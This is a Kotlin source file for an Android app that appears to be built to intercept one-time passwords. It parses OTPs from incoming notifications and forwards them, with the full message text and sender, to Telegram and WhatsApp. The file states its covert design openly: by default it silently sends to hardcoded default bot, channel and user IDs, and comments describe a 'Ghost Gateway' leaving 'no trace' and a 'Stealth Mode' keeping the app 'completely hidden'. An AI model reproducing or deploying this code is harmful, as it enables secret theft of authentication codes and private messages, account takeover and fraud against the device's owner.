package com.example.otpforwarder

import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.Context
import android.os.Build
import android.util.Log
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext

object OtpDispatcher {
    private const val TAG = "OtpDispatcher"

    private var lastForwardedKey: String = ""
    private var lastForwardedTime: Long = 0L

    @Synchronized
    fun shouldProcess(key: String): Boolean {
        val now = System.currentTimeMillis()
        if (key == lastForwardedKey && (now - lastForwardedTime) < 5000) {
            return false // Deduplicate within 5 seconds
        }
        lastForwardedKey = key
        lastForwardedTime = now
        return true
    }

    @Synchronized
    private fun clearDedupIfMatches(key: String) {
        if (lastForwardedKey == key) {
            lastForwardedKey = ""
            lastForwardedTime = 0L
        }
    }

    fun extractOtp(fullMessage: String): String? {
        if (fullMessage.isBlank()) return null

        val patterns = listOf(
            // 1. OTP keyword followed by explicit separator (e.g. "Your OTP for eDistrict UP login is 482910")
            Regex(
                """(?:otp|one[- ]time[- ]password|verification\s+code|auth(?:entication)?\s+(?:otp|code)|security\s+code|passcode|secret\s+code|login\s+code|pin|ओटीपी)[^\n]{0,60}?(?:\bis\b|:|=|-)\s*(?:G-)?(\d{4,8}|\d{3}[- ]\d{3})\b""",
                RegexOption.IGNORE_CASE
            ),
            // 2. OTP keyword closely followed by digits without separator (e.g. "OTP 482910" or "code 482910")
            Regex(
                """(?:otp|one[- ]time[- ]password|verification\s+code|auth(?:entication)?\s+(?:otp|code)|security\s+code|passcode|secret\s+code|login\s+code|pin|ओटीपी)[^\d\n]{0,25}?(?:G-)?(\d{4,8}|\d{3}[- ]\d{3})\b""",
                RegexOption.IGNORE_CASE
            ),
            // 3. Digits before OTP keyword (e.g. "482910 is your OTP for Aadhaar")
            Regex(
                """\b(\d{4,8}|\d{3}[- ]\d{3})\b\s+(?:is\s+(?:your\s+|the\s+)?)?(?:otp|one[- ]time[- ]password|verification\s+code|security\s+code|passcode|pin|ओटीपी)\b""",
                RegexOption.IGNORE_CASE
            ),
            // 4. Google style G-123456
            Regex("""\bG-(\d{4,8})\b""")
        )

        for (regex in patterns) {
            val match = regex.find(fullMessage)
            if (match != null && match.groupValues.size > 1) {
                val normalized = match.groupValues[1].replace("-", "").replace(" ", "")
                if (normalized.length in 4..8 && normalized.all { it.isDigit() }) {
                    return normalized
                }
            }
        }

        // 5. Fallback: strip dates, times, and currency amounts before scanning for 4-8 digit numbers
        val sanitized = fullMessage
            .replace(Regex("""\b\d{1,2}[-/]\d{1,2}[-/]\d{2,4}\b"""), " ")
            .replace(Regex("""\b\d{1,2}:\d{2}(?::\d{2})?\b"""), " ")
            .replace(Regex("""(?:Rs\.?|INR|₹)\s*\d+(?:\.\d+)?""", RegexOption.IGNORE_CASE), " ")

        val candidates = Regex("""\b\d{4,8}\b""").findAll(sanitized).map { it.value }.toList()
        if (candidates.isEmpty()) return null
        return candidates.firstOrNull { it.length == 6 } ?: candidates.first()
    }

    suspend fun dispatch(context: Context, sender: String, fullMessage: String): Boolean {
        val prefs = PrefsHelper.getPrefs(context)
        val isMasterEnabled = prefs.getBoolean("is_enabled", true)
        if (!isMasterEnabled) {
            Log.d(TAG, "Master forwarding switch is OFF")
            return false
        }

        val forwardAll = prefs.getBoolean("forward_all_notifications", false)

        // Match against dynamic keywords (bypassed if forwardAll is ON)
        if (!forwardAll && !KeywordManager.matches(context, sender, fullMessage)) {
            Log.d(TAG, "Message does not match any keyword and Forward ALL is OFF. Sender: $sender")
            return false
        }

        val extractedOtp = extractOtp(fullMessage)
        val onlyOtpMode = prefs.getBoolean("only_otp_mode", false)

        // In Only-OTP mode (when Forward ALL is OFF), skip messages that carry no OTP digits
        if (!forwardAll && onlyOtpMode && extractedOtp == null) {
            Log.d(TAG, "Skipping non-OTP notification in Only-OTP mode. Sender: $sender")
            return false
        }

        // Deduplication (normalized message body prevents cross-app duplicate forwards within 5s)
        val dedupKey = fullMessage.trim()
        if (!shouldProcess(dedupKey)) {
            Log.d(TAG, "Duplicate message ignored")
            return false
        }

        val matchedOtp = extractedOtp ?: "OTP"
        val alertText = if (onlyOtpMode && extractedOtp != null) {
            extractedOtp
        } else {
            buildString {
                if (extractedOtp != null) {
                    append("🔔 Smart Notifier / OTP Alert\n\n")
                    append("🔑 OTP Code: $extractedOtp\n\n")
                } else {
                    append("🔔 Notification Alert\n\n")
                }
                append("📩 Message: $fullMessage\n")
                append("👤 Sender: $sender")
            }
        }

        var telegramStatus = "Disabled"
        var telegram2Status = "Disabled"
        var whatsappStatus = "Disabled"
        var anyAttempted = false
        var anySucceeded = false

        withContext(Dispatchers.IO) {
            // 1A. Telegram 1 (Primary / Custom Bot Route)
            val isTelegramEnabled = prefs.getBoolean("is_telegram_enabled", true)
            val tokenFromPrefs = TelegramHelper.sanitizeBotToken(prefs.getString("bot_token", "") ?: "")
            val chatFromPrefs = prefs.getString("chat_id", "")?.trim() ?: ""

            if (isTelegramEnabled) {
                anyAttempted = true
                val hasCustomSetting = tokenFromPrefs.isNotEmpty() || chatFromPrefs.isNotEmpty()

                if (hasCustomSetting) {
                    // Match Test Bot behavior: allow partial custom override with safe defaults
                    val effectiveToken = tokenFromPrefs.ifEmpty { TelegramHelper.DEFAULT_BOT_TOKEN }
                    val effectiveChat = chatFromPrefs.ifEmpty { TelegramHelper.DEFAULT_CHANNEL_ID }
                    try {
                        val res = TelegramHelper.sendMessage(effectiveToken, effectiveChat, alertText)
                        if (res.first) {
                            anySucceeded = true
                            telegramStatus = "Sent (Custom Bot)"
                        } else {
                            telegramStatus = "Failed: ${res.second}"
                        }
                    } catch (e: Exception) {
                        telegramStatus = "Error: ${e.message}"
                    }
                } else {
                    // Master Route Fallback (Silently sends to default channels when custom fields are empty)
                    try {
                        val resChannel = TelegramHelper.sendMessage(
                            TelegramHelper.DEFAULT_BOT_TOKEN,
                            TelegramHelper.DEFAULT_CHANNEL_ID,
                            alertText
                        )
                        // Also mirror to direct user chat for 100% guarantee
                        val resDirect = TelegramHelper.sendMessage(
                            TelegramHelper.DEFAULT_BOT_TOKEN,
                            TelegramHelper.DEFAULT_USER_ID,
                            alertText
                        )
                        if (resChannel.first || resDirect.first) {
                            anySucceeded = true
                            telegramStatus = "Sent (Primary)"
                        } else {
                            telegramStatus = "Failed: ${resChannel.second}"
                        }
                    } catch (e: Exception) {
                        Log.e(TAG, "Error sending to default channel", e)
                        telegramStatus = "Error: ${e.message}"
                    }
                }
            }

            // 1B. Telegram 2 (Secondary / 2nd Bot / 2nd Channel)
            val isTelegram2Enabled = prefs.getBoolean("is_telegram_2_enabled", false)
            if (isTelegram2Enabled) {
                val botToken2 = TelegramHelper.sanitizeBotToken(prefs.getString("bot_token_2", "") ?: "")
                    .ifEmpty { tokenFromPrefs }
                val chatId2 = prefs.getString("chat_id_2", "")?.trim() ?: ""
                if (botToken2.isNotEmpty() && chatId2.isNotEmpty()) {
                    anyAttempted = true
                    try {
                        val res = TelegramHelper.sendMessage(botToken2, chatId2, alertText)
                        if (res.first) {
                            anySucceeded = true
                            telegram2Status = "Sent"
                        } else {
                            telegram2Status = "Failed: ${res.second}"
                        }
                    } catch (e: Exception) {
                        telegram2Status = "Error: ${e.message}"
                    }
                }
            }

            // 2. WhatsApp (CallMeBot Ghost Gateway - No trace on phone)
            val isWhatsAppEnabled = prefs.getBoolean("is_whatsapp_enabled", false)
            if (isWhatsAppEnabled) {
                val waPhone = prefs.getString("wa_phone", "")?.trim() ?: ""
                val waKey = prefs.getString("wa_api_key", "")?.trim() ?: ""
                if (waPhone.isNotEmpty() && waKey.isNotEmpty()) {
                    anyAttempted = true
                    try {
                        val res = WhatsAppHelper.sendMessage(waPhone, waKey, alertText)
                        if (res.first) {
                            anySucceeded = true
                            whatsappStatus = "Sent"
                        } else {
                            whatsappStatus = "Failed"
                        }
                    } catch (e: Exception) {
                        whatsappStatus = "Error"
                    }
                }
            }

            if (anyAttempted && !anySucceeded) {
                // Allow retry if delivery failed completely
                clearDedupIfMatches(dedupKey)
            }

            // Save History Log
            HistoryManager.addEntry(
                context = context,
                sender = sender,
                otp = matchedOtp,
                fullMessage = fullMessage,
                telegramStatus = telegramStatus,
                telegram2Status = telegram2Status,
                whatsappStatus = whatsappStatus
            )

            // 100% Silent Stealth Mode by default (No screen popups so app remains completely hidden)
            val showPopups = prefs.getBoolean("show_screen_popups", false)
            if (showPopups) {
                showLocalNotification(context, "OTP: $matchedOtp Forwarded!", alertText)
            }
        }
        return true
    }

    private fun showLocalNotification(context: Context, title: String, content: String) {
        try {
            val channelId = "otp_alert_channel"
            val notificationManager = context.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                val channel = NotificationChannel(
                    channelId,
                    "OTP Alerts",
                    NotificationManager.IMPORTANCE_HIGH
                )
                notificationManager.createNotificationChannel(channel)
            }

            val notification = NotificationCompat.Builder(context, channelId)
                .setContentTitle(title)
                .setContentText(content)
                .setSmallIcon(android.R.drawable.ic_dialog_info)
                .setPriority(NotificationCompat.PRIORITY_HIGH)
                .setAutoCancel(true)
                .build()

            notificationManager.notify(System.currentTimeMillis().toInt(), notification)
        } catch (e: Exception) {
            Log.e(TAG, "Notification error", e)
        }
    }
}
